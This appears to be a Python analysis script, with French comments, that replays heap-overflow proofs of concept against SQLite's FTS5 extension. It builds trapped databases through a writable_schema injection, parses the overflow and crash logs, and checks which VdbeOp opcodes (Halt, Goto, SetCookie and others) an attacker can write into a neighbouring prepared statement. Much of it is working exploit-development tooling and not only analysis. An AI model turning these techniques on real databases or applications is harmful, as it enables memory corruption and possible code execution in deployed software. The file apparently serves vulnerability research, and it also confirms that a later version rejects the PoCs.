#!/usr/bin/env python3
"""analyze.py - rejeu complet du sous-agent aop-0112 (labo Linux x86_64).

1. Rejoue Issue 3 (i3_252) et Issue 4 (i4_338) sous XZone simule (bac 1024)
   avec sim_dbg (NB_DBG=1 NB_REPORT=1) : identifie le proprietaire du aOp
   ecrase, verifie qu'il n'est pas re-execute, localise le crash.
2. Rejoue la variante i3_union (2e MATCH dans la meme requete smuggled) :
   la Vdbe corrompue est re-utilisee (sqlite3_bind_blob) -> crash bind.
3. Verifie l'emulateur de cadrage (framing.py) contre les octets mesures et
   les tables de phases VdbeOp (Issue 3 : 8 phases ; Issue 4 PoC : 10 phases ;
   Issue 4 generalise : faisabilite d'un slot Halt/Goto/Integer/ResultRow/
   SetCookie selon le nombre de colonnes).

Sortie : lignes « ok ... » / « FAIL ... », exit 0 si tout passe.
Usage : python3 tools/analyze.py   (WORK=/tmp/aop-0112)
"""
import os
import re
import shutil
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
W = os.environ.get("WORK", "/tmp/aop-0112")
RUN = os.path.join(W, "run")
LOGS = os.path.join(HERE, "logs")
TOOLS = os.path.join(HERE, "tools")
SIM = os.path.join(W, "sim_dbg")
CLI = os.path.join(W, "sq354")
sys.path.insert(0, TOOLS)
import framing  # noqa: E402
import gen_steer  # noqa: E402

os.makedirs(LOGS, exist_ok=True)
os.makedirs(RUN, exist_ok=True)
fails = 0


def ok(cond, msg):
    global fails
    print(("ok   " + msg) if cond else ("FAIL " + msg))
    if not cond:
        fails += 1


def filtered(text):
    """Retire les traces par page [T3]/[T34] (bruit) du log conserve."""
    out = []
    for line in text.splitlines():
        if line.startswith("[T3]") or line.startswith("[T34]"):
            continue
        out.append(line)
    return "\n".join(out) + "\n"


def nm_symbol(path, name):
    for line in subprocess.run(["nm", "-n", path], capture_output=True,
                               text=True).stdout.splitlines():
        parts = line.split()
        if len(parts) == 3 and parts[2] == name:
            return int(parts[0], 16)
    return None


def run_sim(tag, db):
    env = dict(os.environ, NB_DBG="1", NB_REPORT="1")
    r = subprocess.run([SIM, "run", db, os.path.join(RUN, "out_" + tag + ".db")],
                       text=True, capture_output=True, env=env, timeout=180)
    out = (r.stdout or "") + (r.stderr or "")
    open(os.path.join(LOGS, tag + "_dbg.txt"), "w").write(filtered(out))
    return r.returncode, out


def check_case(tag, kind, param, idx, beyond, avar0db):
    """i3_252 / i4_338 : 10 verifications."""
    db = os.path.join(RUN, tag + ".db")
    subprocess.run([sys.executable, os.path.join(TOOLS, "mkdb.py"), kind,
                    str(param), db, CLI], capture_output=True, text=True)
    ok(os.path.exists(db + "_vac.db"), "%s : base piegee %s_vac.db" % (tag, tag))
    rc, out = run_sim(tag, db + "_vac.db")
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+) out\.n=(\d+) nSpace=(\d+) "
                  r"block=(\d+).*beyond_block=(\d+) src_head=([0-9a-f]+)", out)
    ok(m is not None and int(m.group(2)) == 1024 and int(m.group(4)) == 1024
       and int(m.group(5)) == beyond,
       "%s : XZOVERFLOW out.n=1024 block=1024 beyond_block=%d" % (tag, beyond))
    if not m:
        return
    src_head = m.group(6)
    ok(len(src_head) == 64, "%s : src_head 32 o" % tag)
    n = re.search(r"XZREPORT next seq=\d+ alive=1 ptr=(0x[0-9a-f]+) req=1000 "
                  r"block=1024", out)
    ok(n is not None, "%s : voisin vivant req=1000 block=1024" % tag)
    if not n:
        return
    ptr = int(n.group(1), 16)
    ptrs = "0x%x" % ptr
    br = re.search(r"NBREADY p=0x[0-9a-f]+ aOp=%s aVar=(0x[0-9a-f]+) .*?"
                   r"nOp=18 nOpAlloc=25 nMem=7 nVar=2 nCursor=3" % ptrs, out)
    ok(br is not None and int(br.group(1), 16) == ptr + 0x378,
       "%s : NBREADY du bloc = statement FTS5 nOp=18 nOpAlloc=25 ; aVar=aOp+0x378" % tag)
    name = "ft_564_idx" if kind == "3" else "ft_off_idx"
    zsql = ("SELECT pgno FROM 'main'.'%s' WHERE segid=? AND term<=? "
            "ORDER BY term DESC LIMIT 1" % name)
    ex = [ln for ln in out.splitlines()
          if ("NBEXEC" in ln and "aOp=%s " % ptrs in ln and zsql in ln)]
    ok(len(ex) == 1, "%s : NBEXEC du bloc = 1 execution avant l'ecrasement (pIdxSelect)" % tag)
    pos_ov = out.find("XZOVERFLOW")
    post = out[pos_ov:]
    reexec = [ln for ln in post.splitlines()
              if ln.startswith("NBEXEC") and ("aOp=%s " % ptrs) in ln]
    ok(len(reexec) == 0,
       "%s : aucune re-execution du aOp corrompu apres XZOVERFLOW" % tag)
    cl = re.search(r"NBCLEAR p=0x[0-9a-f]+ aOp=%s aVar=0x[0-9a-f]+ aVar0db=(0x[0-9a-f]+) "
                   r".*?zSql=%s" % (ptrs, re.escape(zsql)), out)
    ok(cl is not None and int(cl.group(1), 16) == avar0db,
       "%s : NBCLEAR aVar0db=%#x (Mem.db corrompu par le motif)" % (tag, avar0db))
    rip = re.search(r"SIMSEGV sig=11 addr=\S+ rip=(0x[0-9a-f]+)", out)
    rel = nm_symbol(SIM, "releaseMemArray")
    ok(rip is not None and rel is not None
       and rel <= int(rip.group(1), 16) < rel + 0x100,
       "%s : SIMSEGV dans releaseMemArray (db->pnBytesFreed) rc=%d" % (tag, rc))
    # emulateur de cadrage : doit reproduire les octets MESURES
    if kind == "3":
        st, est, nrem = framing.emit_issue3(framing.issue3_pages(252))
        ok(len(st) == 2020 and est == 1 and nrem == 0,
           "framing : Issue 3 emule = 2020 o emis (nRem 0, eState 1)")
    else:
        st, ir, iw = framing.emit_issue4([framing.issue4_poc_chunk(338)], set((0, 3)))
        ok(len(st) == 3380, "framing : Issue 4 PoC emule = 3380 o emis")
    ok(st[1024:1056].hex() == src_head,
       "%s : emulateur == src_head mesure (octets ecrits au voisin)" % tag)
    mem = framing.parse_mem(st[1024 + 888:1024 + 944])
    ok(mem["db"] == avar0db,
       "%s : emulateur aVar[0].db == aVar0db mesure (%#x)" % (tag, avar0db))


def build_union():
    """Variante i3_union : deux MATCH dans la requete smuggled (UNION ALL)."""
    sel = ("SELECT rowid FROM ft_564 WHERE ft_564 MATCH '{a c} : apple' "
           "UNION ALL SELECT rowid FROM ft_564 WHERE ft_564 MATCH '{a c} : apple';")
    sql = gen_steer.issue3(252).splitlines()
    db = os.path.join(RUN, "i3_union.db")
    sql = [((".open '%s'" % db) if l.startswith(".open ") else l) for l in sql]
    assert sql[-1].startswith("SELECT ")
    if os.path.exists(db):
        os.remove(db)
    subprocess.run([CLI], input="\n".join(sql[:-1]) + "\n", text=True,
                   capture_output=True)
    vac = db + "_vac.db"
    shutil.copyfile(db, vac)
    trap = (".dbconfig defensive off\nCREATE VIEW pwn AS SELECT 1 AS z;\n"
            "PRAGMA writable_schema=ON;\n"
            "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
            "'table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS %s');\n"
            "PRAGMA writable_schema=RESET;\n") % sel.rstrip(";").replace("'", "''")
    subprocess.run([CLI, vac], input=trap, text=True, capture_output=True)
    return vac


def check_union():
    vac = build_union()
    ok(os.path.exists(vac), "i3_union : base construite")
    rc, out = run_sim("i3_union", vac)
    pos = out.find("XZOVERFLOW")
    ok(pos > 0 and "beyond_block=996" in out[pos:pos + 300],
       "i3_union : XZOVERFLOW identique (996 o dans le aOp voisin)")
    if pos < 0:
        return
    post = out[pos:]
    ok("NBEXEC" not in post, "i3_union : pas de step du aOp corrompu")
    ok("SIMSEGV" in post, "i3_union : crash apres l'ecrasement (rc=%d)" % rc)
    tail = post.split("SIMSEGV")[-1]
    ok("sqlite3_bind_blob" in tail,
       "i3_union : le crash passe par sqlite3_bind_blob (Vdbe corrompue re-utilisee)")
    # l'emulateur situe aVar[0] (db) et aVar[1] dans la queue du bloc
    st, _, _ = framing.emit_issue3(framing.issue3_pages(252))
    m0 = framing.parse_mem(st[1024 + 888:1024 + 944])
    tail = st[1024 + 944:1024 + 996] + b"\x00" * 4   # 52 o ecrits / 56
    m1 = framing.parse_mem(tail)
    ok(m0["db"] == 0x8001020202808080 and m1["szMalloc"] == 0x02808080
       and m0["flags"] == 0x0202,
       "framing : Mem aVar[0] flags=0x0202 szMalloc=0x02808080 db=0x8001020202808080")


def check_framing():
    # ---- Issue 3 : table des 8 phases, invariants -------------------------
    U = framing.unit_issue3(0x47, 0x00, 0x00)
    rows = framing.issue3_phase_table(0x47, 0x00, 0x00)
    r0 = rows[0]
    ok(r0["opcode"] == 0x47 and r0["p4type"] == 0 and r0["p5"] == 0x8001
       and r0["p1"] == 0x808080 and r0["p2"] == struct.unpack("<i", bytes([0x47, 0, 1, 0x80]))[0]
       and r0["p3"] == r0["p1"] and r0["p4"] == 0x0080808080010047,
       "Issue 3 P0 : opcode/p4type libres, p5=0x8001, p1=p3=0x808080, p2<0, p4 non canonique")
    # invariants sur un echantillon de valeurs libres
    samples = [(b0, b1, c) for b0 in (0x00, 0x02, 0x47, 0xBC, 0xFF)
               for b1 in (0x00, 0x02, 0x47, 0xFF) for c in (0x00, 0x02, 0x47, 0x7F)]
    bad_canon = 0
    bad_p2pos = 0
    bad_p5 = 0
    bad_fixed = 0
    for b0, b1, c in samples:
        u = framing.unit_issue3(b0, b1, c)
        for ph in range(8):
            f = framing.parse_slot(framing.slot_bytes(u, ph))
            if framing.is_canonical_x86(f["p4"]) and f["p4"] < 0x8080808001:
                bad_canon += 1
            if ph == 0:
                if f["p2"] >= 0:
                    bad_p2pos += 1
                if f["p5"] != 0x8001 or f["p1"] <= 0 or f["p3"] != f["p1"]:
                    bad_p5 += 1
            exp_op = {0: b0, 1: b1, 2: 0x01, 3: 0x80, 4: 0x80, 5: 0x80,
                      6: 0x80, 7: c}[ph]
            if f["opcode"] != exp_op:
                bad_fixed += 1
            if ph == 1 and (f["p4type"] != 1 or f["p5"] != 0x8080):
                bad_fixed += 1
    ok(bad_canon == 0,
       "Issue 3 : p4 jamais plausible (non canonique ou >= 0x8080808001 ; 640 combos x 8 phases)")
    ok(bad_p2pos == 0 and bad_p5 == 0,
       "Issue 3 P0 : p2 toujours < 0, p5=0x8001, p1=p3>0 (Halt ne peut pas etre propre)")
    ok(bad_fixed == 0,
       "Issue 3 : opcode = b0 (P0), b1 (P1), 0x01 (P2), 0x80 (P3..P6), c (P7) ; P1 p4type=1 p5=0x8080")
    # slots 0..24 : meme phase (40 et 8 multiples de 8)
    ok(all(framing.slot_bytes(U, 0) == framing.slot_bytes(U, 8 * k)
           for k in range(1, 5)),
       "Issue 3 : les 5 unites d'un slot et les 25 slots sont identiques (40 = 5x8)")
    # ---- Issue 4 PoC : 10 phases ------------------------------------------
    rows4 = framing.issue4_poc_phase_table()
    ok(all(r["opcode"] in (0x05, 0xFF) for r in rows4)
       and rows4[0]["opcode"] == 0x05
       and all(r["opcode"] == 0xFF for r in rows4[1:]),
       "Issue 4 PoC : opcode = 0x05 (P0) ou 0xFF invalide (P1..P9) ; p4type=-1 (P4_STATIC)")
    ok(rows4[0]["p1"] == -1 and rows4[0]["p2"] == -0xFA0001,
       "Issue 4 PoC P0 : OP_Vacuum avec p1=-1 (index de base invalide)")
    # ---- Issue 4 generalise : faisabilite de slots VdbeOp ----------------
    def slot(op, p1=0, p2=0, p3=0, p4type=0, p4=0, p5=0):
        b = bytearray(40)
        b[0] = op & 0xFF
        b[1] = p4type & 0xFF
        struct.pack_into("<H", b, 2, p5 & 0xFFFF)
        struct.pack_into("<i", b, 4, p1)
        struct.pack_into("<i", b, 8, p2)
        struct.pack_into("<i", b, 12, p3)
        struct.pack_into("<Q", b, 16, p4 & 0xFFFFFFFFFFFFFFFF)
        return bytes(b)

    halt = slot(71)
    ok(not framing.can_emit_issue4(halt, 78)[0] and framing.can_emit_issue4(halt, 79)[0],
       "Issue 4 generalise : slot OP_Halt emettable a partir de nCol=79 (pas 78)")
    ok(framing.can_emit_issue4(slot(9, p2=20), 79)[0],
       "Issue 4 generalise : slot OP_Goto p2=20 emettable (nCol=79)")
    ok(framing.can_emit_issue4(slot(72, p1=5, p2=1), 79)[0]
       and framing.can_emit_issue4(slot(85, p1=1, p2=1), 100)[0],
       "Issue 4 generalise : OP_Integer (nCol=79) et OP_ResultRow (nCol=100) emettables")
    ok(not framing.can_emit_issue4(slot(188), 2000)[0],
       "Issue 4 generalise : opcodes >= 0x80 (ex. Noop 188) non emettables (varint 2 o > nCol)")
    ok(framing.can_emit_issue4(slot(101, p1=2, p2=4, p3=0x11223344), 260)[0],
       "Issue 4 generalise : OP_SetCookie p1=2 p2=4 p3=0x11223344 emettable (nCol=260)")


def check_control():
    """PoC nus (sans VACUUM) : 3.54.0 casse, 3.55.0 rejette (controle)."""
    files = {}
    for tag, n in (("issue3_252", 252), ("issue4_338", 338)):
        p = os.path.join(RUN, tag + ".sql")
        open(p, "w").write(gen_steer.issue3(n) if tag.startswith("issue3")
                           else gen_steer.issue4(n))
        files[tag] = p
    okall354 = True
    okall355 = True
    lines = []
    for tag, p in files.items():
        r1 = subprocess.run([os.path.join(W, "sq354")], stdin=open(p),
                            capture_output=True, text=True, timeout=120)
        r2 = subprocess.run([os.path.join(W, "sq355")], stdin=open(p),
                            capture_output=True, text=True, timeout=120)
        o1 = (r1.stdout or "") + (r1.stderr or "")
        o2 = (r2.stdout or "") + (r2.stderr or "")
        lines.append("== %s 3.54.0 rc=%d ==\n%s\n== %s 3.55.0 rc=%d ==\n%s\n" % (
            tag, r1.returncode, o1[-800:], tag, r2.returncode, o2[-800:]))
        if r1.returncode == 0 or "corruption in table" in o1:
            okall354 = False
        if r2.returncode == 0 or "corruption in table" not in o2:
            okall355 = False
    open(os.path.join(LOGS, "control_354_355.txt"), "w").write("\n".join(lines))
    ok(okall354, "controle 3.54.0 : PoC nus Issue 3/4 -> arret anormal (abort glibc)")
    ok(okall355, "controle 3.55.0 : PoC nus rejetes ('fts5: corruption in table')")


def main():
    check_case("i3_252", "3", 252, 0, 996, 0x8001020202808080)
    check_case("i4_338", "4", 338, 1, 2356, 0xFFFFFF05FFFFFFFF)
    check_union()
    check_framing()
    check_control()
    print()
    if fails:
        print("== %d FAIL" % fails)
        return 1
    print("== ALL OK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
